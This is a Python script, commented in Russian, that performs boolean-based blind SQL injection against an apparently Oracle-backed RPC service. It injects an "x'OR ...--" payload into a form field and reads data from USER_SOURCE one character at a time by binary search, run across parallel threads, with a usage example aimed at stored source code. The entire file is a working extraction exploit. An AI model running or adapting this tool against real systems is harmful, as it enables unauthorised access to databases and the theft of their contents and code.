"""Извлечение строки из скалярного подзапроса через булев канал.

Строку читаем посимвольно: на каждой позиции символ ищется двоичным поиском
по упорядоченному алфавиту (буквы, цифры, пробел) сравнением с диапазоном
литералов; если выражение не влезает в лимит payload, остальные символы
проверяются через CHR(). Если позиция за концом строки, SUBSTR даёт NULL и
чтение останавливается.

    python3 extract_string.py \
        --expr "(SELECT SUBSTR(MIN(NAME),{pos},1) FROM USER_SOURCE WHERE INSTR(TEXT,'IDENTITY')!=0)" \
        --max 30
"""
import argparse
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, request, decode  # noqa: E402

FIO = 'Тест'
MAX_COND = 91
UPPER = [chr(c) for c in range(65, 91)]
LOWER = [chr(c) for c in range(97, 123)]
DIGIT = [chr(c) for c in range(48, 58)]
SPACE = [' ']
PUNCT = [chr(c) for c in range(33, 127) if chr(c) not in UPPER + LOWER + DIGIT + SPACE]


def truth(cond):
    """Один бит: истинно ли условие (скалярный подзапрос исполняется)."""
    if len(cond) > MAX_COND:
        raise ValueError('условие длиннее %d символов: %d' % (MAX_COND, len(cond)))
    frame = build_frame_v(ident='', fio=FIO, unp="x'OR " + cond + "--", mode=10, doctype=12)
    st, data, el = request(frame)
    return '//OK[' in decode(data)


def _fits_range(expr):
    return len(expr) + len(" BETWEEN '' AND ''") <= MAX_COND


def count_rows(where):
    """Число строк, удовлетворяющих условию (двоичный поиск по счётчику)."""
    base = "(SELECT COUNT(*) FROM USER_SOURCE WHERE %s)" % where
    lo, hi = 0, 100000
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if truth("%s BETWEEN %d AND 999999" % (base, mid)):
            lo = mid
        else:
            hi = mid - 1
    return lo


def char_at(expr, pos):
    """Символ на позиции pos (с 1) либо None, если строка там кончилась."""
    sub = expr.replace('{pos}', str(pos))
    if _fits_range(sub):
        for cls in (UPPER, LOWER, DIGIT, SPACE):
            if truth("%s BETWEEN '%s' AND '%s'" % (sub, cls[0], cls[-1])):
                lo, hi = 0, len(cls) - 1
                while lo < hi:
                    mid = (lo + hi) // 2
                    if truth("%s BETWEEN '%s' AND '%s'" % (sub, cls[lo], cls[mid])):
                        hi = mid
                    else:
                        lo = mid + 1
                return cls[lo]
    if truth("%s IS NULL" % sub):
        return None
    for ch in PUNCT:
        if truth("%s=CHR(%d)" % (sub, ord(ch))):
            return ch
    return '?'


def extract(expr, max_len, workers=6, chunk=24):
    """Читает строку окнами по chunk позиций, пока не встретит конец."""
    out = []
    pos = 1
    while pos <= max_len:
        count = min(chunk, max_len - pos + 1)
        with ThreadPoolExecutor(max_workers=workers) as pool:
            chars = list(pool.map(lambda p: char_at(expr, p), range(pos, pos + count)))
        for ch in chars:
            if ch is None:
                return ''.join(out)
            out.append(ch)
        pos += count
    return ''.join(out)


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument('--expr', required=True, help='скалярный подзапрос с плейсхолдером {pos}')
    ap.add_argument('--max', type=int, default=40, help='максимальная длина строки')
    ap.add_argument('--workers', type=int, default=6)
    args = ap.parse_args()

    print(extract(args.expr, args.max, args.workers))


if __name__ == '__main__':
    main()
